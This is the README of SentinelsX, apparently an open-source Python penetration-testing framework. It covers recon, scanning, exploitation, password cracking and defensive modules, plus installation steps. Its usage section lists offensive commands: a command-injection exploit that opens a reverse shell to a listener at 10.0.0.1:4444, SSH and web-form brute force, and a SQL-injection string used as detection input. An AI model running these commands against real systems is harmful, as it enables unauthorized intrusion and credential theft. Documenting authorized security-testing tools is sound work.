# SentinelsX

A comprehensive, **secure penetration-testing framework** written in Python.
SentinelsX integrates native implementations of Strix-like reconnaissance,
NMAP-like network scanning, Metasploit-like exploitation, CyberChef-like data
transformation, and a defensive security module into one extensible framework.

> **Authorized use only.** SentinelsX is intended for use against systems you own
> or are explicitly authorised to test. The operator is responsible for
> complying with all applicable laws and policies.

Released under the [MIT License](../LICENSE). See [SECURITY.md](../SECURITY.md),
[CONTRIBUTING.md](../CONTRIBUTING.md) and [CHANGELOG.md](../CHANGELOG.md).

---

## Features

| Area | Module | Native capabilities |
|------|--------|---------------------|
| Reconnaissance | `modules/recon` | Passive (crt.sh / HackerTarget / VirusTotal / SecurityTrails) & active subdomain enumeration, zone transfer, DNS records, WHOIS, technology fingerprinting |
| Network scanning | `modules/network` | TCP connect / SYN / ACK / UDP scans, version detection (banner grabbing), heuristic OS fingerprinting, service hints |
| Exploitation | `modules/exploit` | Built-in exploit registry (Shellshock CVE-2014-6271, Apache CVE-2021-41773, buffer-overflow template), CVE search, payload generation (linux/x64 reverse TCP shellcode, msfvenom optional backend), reverse-shell session manager |
| Password audit | `modules/password` | Offline hash cracking (MD5/SHA-1/SHA-256/SHA-512/bcrypt) against bundled SecLists wordlists, online brute force (HTTP Basic / HTTP form / SSH / TCP), password mutation generation |
| Data transformation | `modules/data_ops` | Base64/32/hex/URL/HTML/binary/decimal encodings, MD5/SHA-1/SHA-256/SHA-512/HMAC hashing, AES-GCM/AES-CBC/RSA crypto, chainable `Recipe` engine |
| Defensive | `modules/defensive` | Vulnerability assessment with CVSS + remediation, web-attack detection (SQLi/XSS/command-injection), log analysis, CIS-inspired hardening checks, incident-response lifecycle |
| Reporting | `modules/reporting` | JSON / self-contained HTML (Chart.js) / professional PDF reports |
| Automation | `modules/automation` | YAML workflow profiles (recon → scan → defensive → report) and APScheduler-based recurring runs |
| CLI | `cli` | `argparse` + `rich` interface with RBAC-guarded operations |

All capabilities are **native** and self-contained. External tools (NMAP,
Metasploit, CyberChef) are optional backends only.

## Security foundations

* **Encrypted vault** — secrets (API keys, JWT/audit keys) stored in
  `config/vault.enc` encrypted with AES-256-GCM under a PBKDF2-HMAC-SHA256
  derived key from your master password.
* **Authentication** — bcrypt password hashing, PyJWT HS256 session tokens,
  role-based access control (`admin` > `operator` > `viewer`).
* **Tamper-evident audit log** — every action logged to `logs/audit.log` with
  HMAC-SHA256 chaining; alterations are detectable via
  `AuditLogger.verify_chain()`.
* **Input validation** — IP/domain/port validation and shell-sanitisation
  (`core.utils`) applied across every module to prevent command injection/SSRF.
* **OWASP-aware coding** — authenticated encryption, nonce management, secure
  key sizes, input-size DoS guards.

---

## Installation

### Linux / macOS (or Windows via Git Bash / WSL)

```bash
cd sentinelsx
./install.sh          # creates .venv, installs deps, vault, admin user
source .venv/bin/activate
sentinelsx --help
```

### Windows PowerShell

```powershell
cd sentinelsx
powershell -ExecutionPolicy Bypass -File install.ps1
.\.venv\Scripts\Activate.ps1
python -m sentinelsx.cli.main --help
```

### Docker

```bash
docker build -t sentinelsx .
docker run --rm sentinelsx --help
docker run --rm sentinelsx scan --target 127.0.0.1 --ports 22,80,443
```

### Standalone executable (Windows)

```powershell
pip install pyinstaller
pyinstaller sentinelsx.spec --noconfirm      # from the project root
.\dist\sentinelsx.exe --help
```

The one-file build bundles the package, config and data directories into a
single `sentinelsx.exe` (no Python required). Runtime state (SQLite database,
encrypted vault, audit log) is written next to the executable.

### Windows installer

An Inno Setup installer (`installer/sentinelsx.iss`) packages the executable
into `SentinelsX-Setup-<version>.exe` with start-menu/desktop shortcuts and an
optional PATH entry. On GitHub, pushing a `v*` tag runs the release workflow
and attaches both the bare exe and the installer to the release:

```powershell
iscc installer\sentinelsx.iss     # requires Inno Setup 6 + dist\sentinelsx.exe
```

### Manual

```bash
python -m venv .venv && source .venv/bin/activate
pip install -r requirements.txt
python -m sentinelsx.cli.main admin init-vault --master-password 'change-me'
python -m sentinelsx.cli.main admin generate-keys --master-password 'change-me'
python -m sentinelsx.cli.main admin create-user --username admin \
    --password 'ChangeMe!' --role admin
```

> **Windows scan note:** TCP connect scans need no privileges. SYN/ACK/UDP
> scans and OS fingerprinting use scapy and require **Npcap** plus an
> administrator shell (on Linux, root).

---

## Usage

```
sentinelsx recon --target example.com --passive --dns --whois
sentinelsx scan --target 192.168.1.1 --ports 1-1000 --version-detect
sentinelsx scan --target 10.0.0.5 --scan-type syn            # needs raw sockets
sentinelsx exploit --list
sentinelsx exploit --search CVE-2014
sentinelsx exploit --target 10.0.0.5 --exploit http_command_injection \
                --option command=id
sentinelsx exploit --target 10.0.0.5 --exploit http_command_injection \
                --reverse-shell --lhost 10.0.0.1 --lport 4444
sentinelsx transform "SGVsbG8=" --recipe "from_base64,to_hex"
sentinelsx password crack --hash 5f4dcc3b5aa765d61d8327deb882cf99
sentinelsx password crack --hash-file hashes.txt --wordlist 100k --mutations
sentinelsx password brute --target 10.0.0.5 --service ssh --wordlist ssh-top20
sentinelsx password brute --target 10.0.0.5 --service http-form --username admin
sentinelsx password lists
sentinelsx password generate --word acme --output custom.txt
sentinelsx defensive --action detect --data "' OR 1=1 --"
sentinelsx defensive --action assess --scan-result scan.json
sentinelsx report --input scan.json --format html --output report.html
sentinelsx admin create-user --username operator --password 'Passw0rd!' --role operator
sentinelsx admin unlock-vault --master-password 'change-me'
```

Global options: `--verbose`, `--config PATH`, `--vault-password PASSWORD`.
Add `--json` to recon/scan/exploit/defensive for machine-readable output.

### Workflow automation

```bash
sentinelsx ...   # no dedicated CLI yet; use the Python API:
```

```python
from sentinelsx.modules.automation import AutomationManager

am = AutomationManager()
wf = am.full_assessment("example.com")
ctx = am.run(wf)                       # recon -> scan -> defensive -> report
am.save_profile(wf)                    # data/profiles/full-assessment.yaml
am.schedule_daily(wf, hour=2, minute=0)  # nightly runs
```

---

## Testing

```bash
python -m pytest tests/ -v
```

Tests cover `core.crypto`, `core.auth`, `modules.data_ops` and
`modules.defensive` (39 tests). Run `python -m core.crypto`, `-m core.config`
etc. for manual smoke tests.

---

## Project layout

```
sentinelsx/
├── core/            # crypto, auth, config/vault, audit logger, DB, utils
├── modules/
│   ├── recon/       # subdomain/DNS/WHOIS/tech fingerprinting
│   ├── network/     # native NMAP-like scanner + results parser
│   ├── exploit/     # exploit engine, payloads, session manager
│   ├── data_ops/    # CyberChef-like encodings/hashes/crypto/recipes
│   ├── defensive/   # vuln assessment, threat detection, hardening, IR
│   ├── reporting/   # JSON / HTML / PDF reports
│   └── automation/  # workflows + scheduling
├── cli/             # argparse CLI wired to every module
├── data/            # wordlists, payloads, profiles, SQLite DB
├── config/          # settings.yaml + vault.enc (encrypted secrets)
├── tests/           # pytest suite
├── requirements.txt
├── Dockerfile
├── install.sh / install.ps1
└── README.md
```

## Configuration

Non-sensitive settings live in `config/settings.yaml` (timeouts, default
ports, defensive thresholds, max input sizes). Secrets go in the encrypted
vault — never in `settings.yaml`.

## License & responsible use

SentinelsX is a security research and assessment framework. Use it only on
systems you have authorisation to test. Unauthorised scanning or exploitation
is illegal in most jurisdictions.
